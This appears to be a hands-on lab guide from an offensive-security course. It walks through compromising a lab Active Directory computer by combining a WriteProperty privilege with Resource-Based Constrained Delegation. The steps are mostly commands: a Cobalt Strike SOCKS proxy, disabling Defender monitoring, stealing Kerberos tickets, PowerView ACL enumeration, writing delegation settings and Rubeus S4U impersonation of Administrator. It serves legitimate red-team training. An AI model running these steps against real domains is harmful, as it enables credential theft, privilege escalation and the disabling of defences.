!INSTRUCTIONS[](https://raw.githubusercontent.com/ZeroPointSecurity/LabContent/refs/heads/main/header.md)

# Introduction

Hello @lab.User.FirstName @lab.User.LastName.

The objective of this lab is to combine a WriteProperty privilege and Resource-Based Constrained Delegation to compromise a computer.

Log into @lab.VirtualMachine(attacker-desktop).SelectLink with the password +++@lab.VirtualMachine(attacker-desktop).Password+++.

<br />

> [!NOTE]
> @lab.Activity(beacon)

===

## SOCKS

1. [ ] Launch Cobalt Strike and connect to the team server.
1. [ ] Interact with a Beacon and start a socks proxy.
  1. +++socks 1080 socks5+++

1. [ ] From the Windows start menu, launch Proxifier.
2. [ ] It opens minimised in the taskbar, so click it to open the full window.

### Proxy Server

3. [ ] Add the team server as a new proxy server:
    1. **Profile > Proxy Servers**
    2. Click **Add**.
    3. Address: +++10.0.0.5+++
    4. Port: +++1080+++
    5. Protocol: **SOCKS Version 5**
    6. Click **OK**.
    
    > [!HELP] A box will appear asking if you want to use this proxy by default. Click **No**.

    6. Click **OK** again.
    
    > [!HELP] Another box will appear asking if you want to edit Proxification Rules.  Click **Yes**.

### Proxification Rules

1. [ ] Add a new rule that will proxy any traffic from any application, on any port destined for the target network, through the team server.
    1. Click **Add**.
    2. Name: +++Beacon+++
    3. Target hosts: +++10.10.120.0/23+++
    4. Action: **Proxy SOCKS5 10.0.0.5**
    5. Click **OK**.
    6. Click **OK** again.

### DNS

1. [ ] Run Terminal as an administrator.
2. [ ] Add static DNS records for *lon-dc-1* and *contoso.com*:

	```PowerShell
    Add-Content -Path C:\Windows\System32\drivers\etc\hosts -Value "10.10.120.1 lon-dc-1 lon-dc-1.contoso.com contoso.com"
    ```

### Defender

1. [ ] Still in the admin Terminal session, disable real-time protection.
  1. +++Set-MpPreference -DisableRealtimeMonitoring $true+++

### Credentials

1. [ ] In the medium-integrity Beacon running as pchilds, extract their TGT.
    1. +++krb_tgtdeleg+++

1. [ ] On the Attacker desktop, run a netonly process.
    1. +++runas /netonly /user:CONTOSO\pchilds powershell+++

1. [ ] Request a service ticket for LDAP through the proxy.

	```Terminal-nocolor
    C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgs /ticket:[TGT] /service:ldap/lon-dc-1 /dc:lon-dc-1 /ptt
    ```

===

## Enumeration

1. [ ] Import PowerView.
  1. +++ipmo C:\Tools\PowerSploit\Recon\PowerView.ps1+++

1. [ ] Find principals that have *WriteProperty* privileges on the *msDS-AllowedToActOnBehalfOfOtherIdentity* attribute of computers.

    ```PowerShell
    Get-DomainComputer -Server 'lon-dc-1' | Get-DomainObjectAcl -Server 'lon-dc-1' | ? { $_.ObjectAceType -eq '3f78c3e5-f79a-46bd-a0b8-9d18116ddc79' -and $_.ActiveDirectoryRights -eq 'WriteProperty' } | select ObjectDN,SecurityIdentifier
    ```

    > [!HELP] This will show that a principal ending in RID 1107 has this privilege over multiple computers.

1. [ ] Query LDAP to discover what this SID is (a user or group, etc).

    ```PowerShell
    Get-DomainObject -LDAPFilter '(objectSid=S-1-5-21-3926355307-1661546229-813047887-1107)' -Server 'lon-dc-1'
    ```

    > [!HELP] This will show that it's a domain group called "Server Admins", and that *rsteel* is a member.

1. [ ] Go back to Cobalt Strike and use the high-integrity Beacon to dump the TGT for rsteel.
2. [ ] In the netonly process on the Attacker Desktop, purge LDAP ticket for pchilds.
    
    ```Terminal-nocolor
    C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe purge
    ```

1. [ ] Request a new LDAP service ticket with rsteel's TGT.

	```Terminal-nocolor
	C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgs /ticket:[TGT] /service:ldap/lon-dc-1 /dc:lon-dc-1 /ptt
    ```

===

## Exploitation

1. [ ] Sanity check for any existing RBCD configurations.

    ```PowerShell
    Get-ADComputer -Filter * -Properties PrincipalsAllowedToDelegateToAccount -Server 'lon-dc-1' | select Name,PrincipalsAllowedToDelegateToAccount
    ```

    > [!HELP] This shows that there's already an RBCD configuration between *lon-ws-1* and *lon-fs-1*.  We need to be careful not to remove this by mistake.

1. [ ] Add a new RBCD config between *lon-fs-1* and *lon-wkstn-1*, making sure not to overwrite the existing entry.

    ```PowerShell
    $ws1 = Get-ADComputer -Identity 'lon-ws-1' -Server 'lon-dc-1'
    $wkstn1 = Get-ADComputer -Identity 'lon-wkstn-1' -Server 'lon-dc-1'
    Set-ADComputer -Identity 'lon-fs-1' -PrincipalsAllowedToDelegateToAccount $ws1,$wkstn1 -Server 'lon-dc-1'
    ```

1. [] Verify that *lon-wkstn-1* was added.
  
    ```PowerShell
    Get-ADComputer -Identity 'lon-fs-1' -Properties PrincipalsAllowedToDelegateToAccount -Server 'lon-dc-1' | select Name,PrincipalsAllowedToDelegateToAccount
    ```

1. [ ] Go back to Cobalt Strike again, and dump the TGT for *lon-wkstn-1*.

1. [ ] Request a usable service ticket for *cifs/lon-fs-1*, impersonating the default domain administrator.
  
    ```PowerShell-nocolor
    C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe s4u /user:lon-wkstn-1$ /impersonateuser:Administrator /msdsspn:cifs/lon-fs-1 /ticket:[TGT] /dc:lon-dc-1 /outfile:C:\Users\Attacker\Desktop\
    ```

1. [ ] Use the ticket to list the C$ share on *lon-fs-1*.

1. [ ] On the Attacker Desktop, restore the RBCD configuration back to how it was.

    ```PowerShell
    Set-ADComputer -Identity 'lon-fs-1' -PrincipalsAllowedToDelegateToAccount $ws1 -Server 'lon-dc-1'
    Get-ADComputer -Identity 'lon-fs-1' -Properties PrincipalsAllowedToDelegateToAccount -Server 'lon-dc-1' | select Name,PrincipalsAllowedToDelegateToAccount
    ```

<br />

> [!KNOWLEDGE] In this lab, you have learned how to leverage a WriteProperty primitive with RBCD to compromise a computer.